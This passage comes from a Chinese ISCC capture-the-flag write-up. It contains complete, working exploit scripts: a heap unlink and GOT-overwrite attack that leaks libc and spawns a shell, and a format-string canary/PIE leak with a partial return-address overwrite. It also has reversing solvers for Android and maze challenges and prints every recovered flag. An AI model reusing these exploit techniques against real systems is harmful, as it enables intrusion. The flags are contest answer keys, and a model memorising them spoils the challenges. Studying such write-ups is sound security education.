然后填充到 chunk1 的 chunk header，覆盖：

```text
chunk1.prev_size = 0x80
chunk1.size      = 0x90
```

这里 `0x90` 清掉了 `PREV_INUSE` 位。随后 `free(chunk1)` 时，glibc 会认为前一个 chunk 空闲并执行 unlink。由于：

```text
fake->fd->bk == fake
fake->bk->fd == fake
```

检查可以通过，unlink 后 `chunks[0]` 会被写成 `chunks - 0x18`，从而可以通过修改 chunk0 来改写 `chunks` 数组内容。

把 `chunks` 数组布置成：

```text
chunks[1] = free@got
chunks[2] = puts@got
```

再执行：

```text
modify(1, puts@plt)
remove(2)
```

因为 `free@got` 已经被改成 `puts@plt`，`remove(2)` 实际执行的是：

```c
puts(puts@got);
```

这样就泄露 `puts` 的 libc 地址。根据附件 libc：

```python
libc_base = puts_addr - 0x6f6a0
system    = libc_base + 0x453a0
```

最后把 `free@got` 改为 `system`，创建内容为 `sh` 或 `/bin/sh` 的 chunk，释放它即可得到 shell：

```text
free("sh") => system("sh")
```

Flag

```
ISCC{51553a61-ceb5-4304-8453-095a457252c2}
```

Exp

```python
#!/usr/bin/env python3
import socket
import struct
import sys


HOST = sys.argv[1] if len(sys.argv) > 1 else "39.96.193.120"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 55555

CHUNKS = 0x6020C0
FREE_GOT = 0x602018
PUTS_GOT = 0x602020
PUTS_PLT = 0x4006D0

PUTS_OFF = 0x6F6A0
SYSTEM_OFF = 0x453A0

MENU = b"CMD >> "
POST_CMD = (
    b"cat /flag* 2>/dev/null; "
    b"cat /home/*/flag* 2>/dev/null; "
    b"cat /root/flag* 2>/dev/null; "
    b"exit"
)


def p64(x):
    return struct.pack("<Q", x)


def recv_until(sock, marker):
    data = b""
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            raise EOFError(f"closed while waiting for {marker!r}")
        data += chunk
    return data


def sendline(sock, data):
    sock.sendall(data + b"\n")


def create(sock, idx, size, wait_menu=True):
    if wait_menu:
        recv_until(sock, MENU)
    sendline(sock, b"1")
    recv_until(sock, b"Serial: ")
    sendline(sock, str(idx).encode())
    recv_until(sock, b"Size: ")
    sendline(sock, str(size).encode())


def modify(sock, idx, data, wait_menu=True):
    if wait_menu:
        recv_until(sock, MENU)
    sendline(sock, b"2")
    recv_until(sock, b"Serial: ")
    sendline(sock, str(idx).encode())
    recv_until(sock, b"Update Data: ")
    sock.sendall(data)


def remove(sock, idx, wait_menu=True):
    if wait_menu:
        recv_until(sock, MENU)
    sendline(sock, b"3")
    recv_until(sock, b"Serial: ")
    sendline(sock, str(idx).encode())


def unlink_payload():
    payload = b"".join(
        [
            p64(0),
            p64(0x80),
            p64(CHUNKS - 0x18),
            p64(CHUNKS - 0x10),
        ]
    )
    payload = payload.ljust(0x80, b"A")
    payload += p64(0x80) + p64(0x90)
    return payload


def rewrite_table_payload():
    return b"B" * 0x18 + p64(CHUNKS - 0x18) + p64(FREE_GOT) + p64(PUTS_GOT)


def trigger_system(sock, arg):
    payload = arg + b"\x00"
    create(sock, 3, max(0x80, len(payload)))
    modify(sock, 3, payload)
    remove(sock, 3)


def main():
    sock = socket.create_connection((HOST, PORT), timeout=5)
    sock.settimeout(5)

    for i in range(3):
        create(sock, i, 0x80)

    modify(sock, 0, unlink_payload())
    remove(sock, 1)

    modify(sock, 0, rewrite_table_payload())
    modify(sock, 1, p64(PUTS_PLT))
    remove(sock, 2)

    blob = recv_until(sock, MENU)
    leak = blob.split(b"\n[+] Removed.\n")[0]
    puts_addr = struct.unpack("<Q", leak.ljust(8, b"\x00"))[0]
    libc_base = puts_addr - PUTS_OFF
    system_addr = libc_base + SYSTEM_OFF

    print(f"puts  = {hex(puts_addr)}")
    print(f"libc  = {hex(libc_base)}")
    print(f"system= {hex(system_addr)}")

    modify(sock, 1, p64(system_addr), wait_menu=False)
    trigger_system(sock, b"sh")
    sendline(sock, POST_CMD)

    out = b""
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            out += chunk
    except (TimeoutError, OSError):
        pass
    finally:
        sock.close()

    sys.stdout.write(out.decode("latin1", "ignore"))


if __name__ == "__main__":
    main()
```

# 擂台赛

## Pwn1 Sea

先使用 checksec 查看保护：

```
checksec sea
```

程序保护如下：

```
Arch:       amd64-64-little
RELRO:      Partial RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
SHSTK:      Enabled
IBT:        Enabled
Stripped:   No
```

可以看到：

开启 Canary、开启 NX、开启 PIE、没有 strip

因此符号信息还在，可以直接分析函数

在 IDA 中查看函数列表，可以发现一个比较可疑的函数：

```
system_reboot_comms
```

反编译后内容如下：

```
void system_reboot_comms()
{
    puts("[+] Comm-Link Re-established. Entering Maintenance Shell.");
    system("cat flag.txt");
    exit(0);
}
```

这里实际上已经是一个后门函数。

只要控制返回地址跳转到这里，就能直接输出 flag。

不过需要注意：

真正利用时不能跳到函数开头，而是跳到：

```
0x122e
```

也就是跳过：

```
push rbp
```

因为当前是通过 ret 劫持进入函数，如果再次执行函数序言，会破坏原本栈结构，容易导致程序异常退出。

因此目标地址为：

```
target = system_reboot_comms + 5
```

程序的核心漏洞位于：

```
process_emergency_command()
```

关键代码如下：

```
read(0, buf, 0x7c);
printf(buf);
```

这里同时存在两个漏洞：

1. 格式化字符串漏洞

用户输入会直接作为：

```
printf(buf)
```

的格式串。

因此可以利用：

```
%p
```

泄露栈上的数据。

2. 栈溢出漏洞

缓冲区大小只有：

```
0x70
```

但是 read 长度却是：

```
0x7c
```

因此会发生一个有限长度的栈溢出。

虽然无法覆盖太多内容，但足够修改：

​	canary 后面的内容

​	返回地址低位

泄露 Canary 和 PIE

由于开启了 Canary，必须先泄露 canary。

本地调试枚举格式化字符串参数：

```
%1$p
%2$p
...
```

最终发现：

```
%21$p -> canary
%23$p -> main 返回地址
```

exp 中使用：

```
io.send(b"%21$p.%23$p\x00")
```

程序返回：

```
0x74b292926ce61300.0x55afe5d6f3fb
```

解析得到：

```
canary = 0x74b292926ce61300
main_ret = 0x55afe5d6f3fb
```

计算 PIE 基址

泄露得到的是：

```
main + 0x13fb
```

因此：

```
pie_base = main_ret - 0x13FB
```

然后计算后门函数：

```
target = pie_base + 0x122E
```

运行时输出：

```
[+] canary   = 0x74b292926ce61300
[+] main_ret = 0x55afe5d6f3fb
[+] pie_base = 0x55afe5d6e000
[+] target   = 0x55afe5d6f22e
```

构造栈溢出

函数栈布局如下：

```
buf        -> rbp-0x70
canary     -> rbp-0x8
saved rbp
ret addr
```

因此：

```
0x70 - 0x8 = 0x68
```

也就是说：

```
payload = b"A" * 0x68
payload += p64(canary)
payload += b"B" * 8
payload += p16(target & 0xffff)
```

这里有一个关键点：

程序最多只能读：

```
0x7c
```

因此无法完整覆盖 8 字节返回地址。

但是：原返回地址：`pie_base + 0x13fb`，后门地址：`pie_base + 0x122e`

高位完全相同。

因此只需要覆盖：

```
低 2 字节
```

即可完成跳转。

这也是本题利用的核心。

完整 exp 如下：

```
from pwn import *

HOST = "39.96.193.120"
PORT = 10009

context.arch = "amd64"

io = remote(HOST, PORT)

# 泄露 canary 和 PIE
io.recvuntil(b"> ")

io.send(b"%21$p.%23$p\x00")

leak = io.recvuntil(b"> ")

leak_line = leak.split(b"[Remaining")[0].strip()

canary_s, ret_s = leak_line.split(b".")[:2]

canary = int(canary_s, 16)
main_ret = int(ret_s, 16)

pie_base = main_ret - 0x13FB
target = pie_base + 0x122E

print(f"[+] canary   = {hex(canary)}")
print(f"[+] main_ret = {hex(main_ret)}")
print(f"[+] pie_base = {hex(pie_base)}")
print(f"[+] target   = {hex(target)}")

# 栈溢出
payload = b"A" * 0x68
payload += p64(canary)
payload += b"B" * 8
payload += p16(target & 0xffff)

io.send(payload)

io.interactive()
```

得到 flag：

```
ISCC{dc486b2c-737d-4562-b49d-376bb1af74d0}
```

## Mobile1 深海金库

附件给出的是一个 Android APK 文件 `app-release-01.apk`。先对 APK 进行基础检查，可以发现其中除了常规的 `classes.dex` 和资源文件之外，还存在多个架构对应的 native 库：

```
lib/arm64-v8a/libsecure_verify.so
lib/armeabi-v7a/libsecure_verify.so
lib/x86/libsecure_verify.so
lib/x86_64/libsecure_verify.so
```

这通常意味着关键校验逻辑并不完全位于 Java 层，而是会调用 JNI 进入 native 层完成最终验证，因此后续需要同时分析 Java 与 SO 文件。

Java 层分析

使用 Jadx 打开 APK 后，可以定位到主包名：

```
com.example.mobile02
```

程序入口位于 `MainActivity`。

在 `onCreate()` 中，程序初始化按钮和输入框，并绑定点击事件：

```
button.setOnClickListener(...)
```

不过这里并不会直接进行 flag 校验，而只是更新一个内部状态。

继续跟踪后发现：

```
SystemEnvironmentManager.prepareContext(button, securityCoreProcessor);
```

真正关键的逻辑在：

```
if (Debug.isDebuggerConnected() || CLICK_TRIGGER.get() < 3) {
    return;
}
```

也就是说：

- 前三次点击仅用于增加计数；
- 当点击次数达到 3 次后；
- 才会通过反射动态注册长按监听。

因此真正触发校验的方法是：

```
点击按钮三次 → 长按按钮
```

这也是题目中的一个小隐藏点。

Flag 校验入口

长按事件会进入：

```
SecurityCoreProcessor.onLongClick()
```

其中首先进行格式判断：

```
str.startsWith("ISCC{") && str.endsWith("}")
```

因此 flag 格式固定为：

```
ISCC{xxxx}
```

随后程序调用：

```
FlagValidator.doFinalCheck(...)
```

继续跟踪：

```
mainActivity.nativeVerify(
    CryptoEngine.performTransformation(
        str.substring(5, str.length() - 1)
    )
);
```

这里可以看出：

1. 仅取花括号内部内容；
2. 先执行 Java 层变换；
3. 再进入 native 层验证。

Java 层加密逻辑

`CryptoEngine.performTransformation()` 核心代码如下：

```
byte[] bytes = str.getBytes(StandardCharsets.US_ASCII);

for (int i = 0; i < bytes.length; i++) {

    int v = bytes[i] & 0xff;

    if (v >= 32 && v <= 126) {
        v = ((v - 25) % 95) + 32;
    }

    state = (v + (i % 2 == 0 ? 8 : -8) + (state % 4)) & 0xff;

    bytes[i] = (byte) state;
}
```

整理后可以得到三层处理：

1. 可打印字符偏移

对 ASCII 可打印字符进行循环映射。

实际效果等价于：

```
+7 (mod 95)
```

2. 奇偶位扰动

```
偶数位 +8
奇数位 -8
```

3. 链式依赖

当前字节还依赖：

```
上一输出字节 % 4
```

因此不能独立逐字节逆向，而必须顺序恢复。

Native 层分析

程序加载的 SO 文件：

```
System.loadLibrary("secure_verify");
```

使用 IDA 打开 `libsecure_verify.so` 后，可以看到几个关键函数：

```
verify_bridge
SV::v
process_fib_stream
encode_b64
```

JNI 注册后，Java 层的：

```
nativeVerify()
```

最终会进入：

```
SV::v()
```

该函数整体流程：

```
输入数据
   ↓
Fibonacci 异或
   ↓
自定义 Base64 编码
   ↓
与目标字符串比较
```

Fibonacci 流异或

`process_fib_stream()` 的逻辑比较简单：

```
a, b = 1, 1

for i in range(len(data)):
    data[i] ^= a & 0xff
    a, b = b, (a + b) & 0xff
```

生成的序列为：

```
1 1 2 3 5 8 13 21 ...
```

程序会使用 Fibonacci 数列对输入逐字节异或。

自定义 Base64

SO 中并未使用标准 Base64 表，而是构造了一张新的编码表：

```
zKJUExRaVtM3Ydv5TQIsWD1frnHC78Lckl6euPh9AGoj0SgN4Zp+OwXi2F/ybmBq
```

最终比较目标串：

```
cUdltutGeWWIUm+7OE4ce3wi
```

因此正确的逆向流程应该是：

```
目标串
→ 自定义 Base64 逆映射
→ Base64 解码
→ Fibonacci 逆异或
→ Java 层逆变换
```

逆向恢复

首先将自定义 Base64 映射回标准表：

```
ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/
```

恢复后可得到正确 Base64 数据。

Base64 解码后得到：

```
7c33612642698d45120fdcdcd04c1f8cbd77
```

随后再逆 Fibonacci 异或，可得到 Java 层输出目标。

Java 层逆变换

由于正向逻辑为：

```
out = shifted + alt + prev%4
```

因此逆向过程：

```
shifted = out - alt - prev%4
```

然后再恢复字符循环位移即可。

最终得到花括号内部字符串：

```
n2R#7_pQ!9vL*5mWnp
```

因此完整 flag 为：

```
ISCC{n2R#7_pQ!9vL*5mWnp}
```

解题脚本

```
import base64

CUSTOM = "zKJUExRaVtM3Ydv5TQIsWD1frnHC78Lckl6euPh9AGoj0SgN4Zp+OwXi2F/ybmBq"
STD = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
TARGET = "cUdltutGeWWIUm+7OE4ce3wi"

def custom_decode(s):
    table = str.maketrans(CUSTOM, STD)
    return base64.b64decode(s.translate(table))

def undo_fib(data):
    out = bytearray()

    a, b = 1, 1

    for x in data:
        out.append(x ^ (a & 0xff))
        a, b = b, (a + b) & 0xff

    return bytes(out)

def undo_java(data):

    res = bytearray()
    prev = 0

    for i, y in enumerate(data):

        alt = 8 if i % 2 == 0 else -8

        shifted = (y - alt - (prev % 4)) & 0xff

        ch = ((shifted - 32 - 7) % 95) + 32

        res.append(ch)

        prev = y

    return res.decode()

raw = custom_decode(TARGET)

java_target = undo_fib(raw)

inner = undo_java(java_target)

print(f"ISCC{{{inner}}}")
```

最终 Flag

```
ISCC{n2R#7_pQ!9vL*5mWnp}
```

## Mobile2 深潮协定

使用 Jadx 查看代码后，主要逻辑集中在：

```text
cn.iscc.deepseal
```

下面几个类比较关键：

```text
FlagValidator
CryptoEngine
NativeBridge
Telemetry
```

其中真正的入口函数位于：

```java
FlagValidator.check()
```

核心逻辑如下：

```java
if (str.startsWith("ISCC{") && str.endsWith("}")) {

    return NativeBridge.verify(
        context,
        CryptoEngine.transform(
            context,
            str.substring(5, str.length() - 1)
        )
    );
}
```

这里能够确认：

flag 格式固定为：

```text
ISCC{...}
```

实际参与加密的是花括号内部内容；

校验流程为：

```text
Java transform
   ↓
native verify
```

继续跟踪 `CryptoEngine.transform()`。

程序首先读取 `telemetry.bin`，然后取出两个数组：

```text
shifts
mask
```

随后对输入逐字节处理：

```java
int v = bytes[i] & 0xff;

if (v >= 32 && v <= 126) {
    v = (((v - 32)
        + (shifts[i % shifts.length] & 0xff)
    ) % 95) + 32;
}

acc = (
    (v ^ (mask[i % mask.length] & 0xff))
    + acc
    + (i * 3)
) & 255;

out[i] = (byte) acc;
```

这个过程本质上由三部分组成：

1 ASCII 循环偏移

仅对可打印字符处理：

```text
(v - 32 + shift) % 95 + 32
```

属于标准循环位移。

2 mask 异或

当前字符会与 mask 数组循环异或。

3 累加链

当前输出还会叠加：

```text
上一位输出 + i*3
```

因此当前字节依赖前一个输出值。

不过整体仍然是可逆的。

逆向公式可以整理为：

```python
shifted = ((cur - prev - i * 3) & 0xff) ^ mask[i % len(mask)]

original = (
    (shifted - 32 - shifts[i % len(shifts)])
    % 95
) + 32
```

telemetry.bin 分析

`Telemetry.load()` 会读取：

```text
assets/telemetry.bin
```

文件内容如下：

```text
0b04110916060d
1337c0de42a5197f
Qh2s7Ca9VxN4fKpB8J1mL+zoF0ewAyOu3DrRYSgPItU6McdkXl/WTnGEZ5ivbHjq
T8GHtJzYDRX7siXzWKLJCGlrpi1sVwnvMhZCPj3jwDWYU4Y=
```

前两行对应：

```text
shifts
mask
```

后两行在 Java 层没有使用，因此可以判断：

​	第三行大概率是自定义 Base64 字母表；

​	第四行则是 native 层真正比较的目标数据。

Native 层分析

Java 中只声明了一个 native 方法：

```java
public static native boolean verify(Context context, byte[] bArr);
```

进入 `libdeepseal.so` 后，可以看到几个关键符号：

```text
custom_b64_decode
apply_native_lfsr_mix
```

说明 native 层主要进行了：

```text
自定义 Base64 解码
+
LFSR XOR 混淆
```

自定义 Base64

native 中会读取：

```text
telemetry.bin 第三行
```

作为 Base64 alphabet。

第四行则作为 target。

因此解码方式不是标准 Base64，而是：

```text
自定义字符表 Base64
```

实现逻辑与普通 Base64 类似，只是字符映射不同。

LFSR 流分析

重点函数：

```text
apply_native_lfsr_mix
```

整理伪代码如下：

```python
state = 0x5d

for i in range(n):

    bit = (
        state
        ^ (state >> 2)
        ^ (state >> 3)
        ^ (state >> 5)
    ) & 1

    state = ((state >> 1) | (bit << 7)) & 0xff

    buf[i] ^= (state + i * 7) & 0xff
```

这是典型的：

```text
LFSR 生成 XOR 流
```

因为是 XOR，所以：

```text
加密 == 解密
```

因此 native 层逆向流程为：

```text
target
↓
custom base64 decode
↓
再做一次 LFSR XOR
↓
得到 Java transform 输出
```

最终脚本如下：

```python
#!/usr/bin/env python3

SHIFTS_HEX = "0b04110916060d"
MASK_HEX = "1337c0de42a5197f"

ALPHABET = "Qh2s7Ca9VxN4fKpB8J1mL+zoF0ewAyOu3DrRYSgPItU6McdkXl/WTnGEZ5ivbHjq"

TARGET = "T8GHtJzYDRX7siXzWKLJCGlrpi1sVwnvMhZCPj3jwDWYU4Y="


def custom_b64_decode(data, alphabet):

    table = {c: i for i, c in enumerate(alphabet)}

    value = 0
    bits = -8

    out = bytearray()

    for ch in data:

        if ch == "=":
            break

        value = (value << 6) | table[ch]
        bits += 6

        if bits >= 0:
            out.append((value >> bits) & 0xff)
            bits -= 8

    return bytes(out)


def lfsr_stream(size):

    state = 0x5d

    out = bytearray()

    for i in range(size):

        bit = (
            state
            ^ (state >> 2)
            ^ (state >> 3)
            ^ (state >> 5)
        ) & 1

        state = ((state >> 1) | (bit << 7)) & 0xff

        out.append((state + i * 7) & 0xff)

    return bytes(out)


def reverse_java(data, shifts, mask):

    prev = 0

    out = bytearray()

    for i, cur in enumerate(data):

        shifted = (
            ((cur - prev - i * 3) & 0xff)
            ^ mask[i % len(mask)]
        )

        original = (
            (shifted - 32 - shifts[i % len(shifts)])
            % 95
        ) + 32

        out.append(original)

        prev = cur

    return bytes(out)


def main():

    shifts = bytes.fromhex(SHIFTS_HEX)
    mask = bytes.fromhex(MASK_HEX)

    decoded = custom_b64_decode(TARGET, ALPHABET)

    native_reversed = bytes(
        x ^ y
        for x, y in zip(decoded, lfsr_stream(len(decoded)))
    )

    inner = reverse_java(
        native_reversed,
        shifts,
        mask
    )

    print(f"ISCC{{{inner.decode()}}}")


if __name__ == "__main__":
    main()
```

最终 Flag

```text
ISCC{abyssal_vows_bind_the_last_protocol}
```

## Reverse1 像素迷宫

程序初步分析

使用 IDA 打开后，可以看到程序为：

```
Windows x64
MinGW/GCC 编译
```

并且保留了不少符号信息。

字符串窗口中能直接发现：

```
===PixelMaze===
Enter flag:
Incorrect!
Correct!
ISCC{
```

说明程序本身没有加壳，逻辑比较直接。

继续查看符号表，可以定位到几个关键函数：

```
decryptPixel
getDecryptedPixel
isValidMove
validatePath
extractPath
```

仅从命名基本就能推断整个流程：

```
输入 flag
   ↓
提取路径
   ↓
检查路径是否合法
   ↓
验证是否走出迷宫
```

flag 格式分析

在 `extractPath()` 中，程序会首先检查输入格式。

逻辑比较简单：

```
startswith("ISCC{")
endswith("}")
```

随后提取中间内容作为真正参与校验的路径字符串：

```
ISCC{path}
```

并且路径只允许以下字符：

```
N
E
S
W
```

分别对应：

```
北 东 南 西
```

如果出现其他字符，路径会被直接判定非法。

像素解密逻辑

关键函数：

```
decryptPixel(int)
```

反汇编后非常短：

```
mov eax, ecx
xor eax, 7Fh
ret
```

因此像素的解密方式实际上只有一步：

```
decoded = encrypted ^ 0x7f;
```

也就是说：

```
所有像素都被异或了 0x7f
```

恢复后才能得到真正的迷宫信息。

像素含义分析

真正关键的是：

```
isValidMove()
```

程序并不是简单判断：

```
0 = 墙
1 = 路
```

而是把解密后的像素低位作为：

```
方向 bitmask
```

核心逻辑如下：

```
switch (dir) {

case 'E':
    return pixel & 1;

case 'W':
    return (pixel >> 1) & 1;

case 'S':
    return (pixel >> 2) & 1;

case 'N':
    return (pixel >> 3) & 1;
}
```

因此四个 bit 分别表示：

| bit  | 方向  |
| ---- | ----- |
| bit0 | East  |
| bit1 | West  |
| bit2 | South |
| bit3 | North |

也就是说：

```
每个像素记录的是“当前格子允许往哪些方向移动”
```

这也是题目提示：

```
不是0和1
```

真正想表达的内容。

迷宫校验流程

`validatePath()` 的逻辑如下：

程序从：

```
(0,0)
```

开始。

然后依次读取路径字符。

每走一步：

1 检查当前格子是否允许这个方向；

2 更新坐标；

3 判断是否越界；

4 检查是否到达终点。

核心逻辑可以概括为：

```
if (!isValidMove(y, x, dir))
    return false;
```

最终目标位置：

```
(9,9)
```

并且：

```
到达终点时必须刚好走完最后一步
```

因此本题本质上就是：

```
在 10x10 的方向迷宫中寻找一条合法路径
```

提取迷宫数据

程序内部保存了一张：

```
10 x 10
```

的像素矩阵。

将其全部：

```
^ 0x7f
```

之后即可得到真实 bitmask。

随后就可以按照：

```
E/W/S/N
```

四个方向做图搜索。

BFS 解迷宫

由于迷宫规模很小，直接 BFS 即可。

脚本如下：

```
from collections import deque

maze = [
    [0x04,0x01,0xb1,0xc3,0x52,0xd1,0xd1,0xf4,0x21,0xb4],
    [0x64,0x51,0xb1,0x01,0xf4,0xb8,0x24,0x82,0xb4,0xf6],
    [0xa1,0x78,0x84,0xf2,0xf1,0x28,0xe1,0x84,0xdc,0xc9],
    [0xe5,0xf4,0x24,0xc8,0xa2,0x02,0x92,0x14,0xf8,0x68],
    [0xa9,0xfa,0x74,0x35,0xa4,0x86,0xe8,0x84,0x49,0x33],
    [0x84,0xd2,0x62,0xf8,0x9c,0xda,0x98,0xa2,0x71,0xd2],
    [0x74,0x76,0x81,0xe4,0xb8,0xb1,0x01,0x94,0x25,0xc2],
    [0xc1,0xc1,0x48,0x51,0x01,0xc8,0xf4,0x62,0x19,0xe2],
    [0x11,0x35,0x43,0x25,0x02,0xd6,0x41,0x91,0x51,0x94],
    [0x09,0x91,0x32,0x73,0x18,0x36,0xd2,0x03,0x42,0x7f],
]

moves = [
    ("E", 0, 1, 1),
    ("W", 0, -1, 2),
    ("S", 1, 0, 4),
    ("N", -1, 0, 8),
]

q = deque([((0,0), "")])

visited = {(0,0)}

while q:

    (y, x), path = q.popleft()

    if (y, x) == (9, 9):
        print(path)
        break

    mask = maze[y][x]

    for ch, dy, dx, bit in moves:

        if not (mask & bit):
            continue

        ny = y + dy
        nx = x + dx

        if 0 <= ny < 10 and 0 <= nx < 10:

            if (ny, nx) not in visited:

                visited.add((ny, nx))

                q.append(((ny, nx), path + ch))
```

求得最终路径

运行后得到：

```
SSENEEESENNEESWSESSSWNNWWWNWSSSWWSSEENESEENEESWSEEES
```

因此最终 flag：

```
ISCC{SSENEEESENNEESWSESSSWNNWWWNWSSSWWSSEENESEENEESWSEEES}
```

将结果输入程序：

```
===PixelMaze===
Enter flag:
Correct!
```

验证通过。
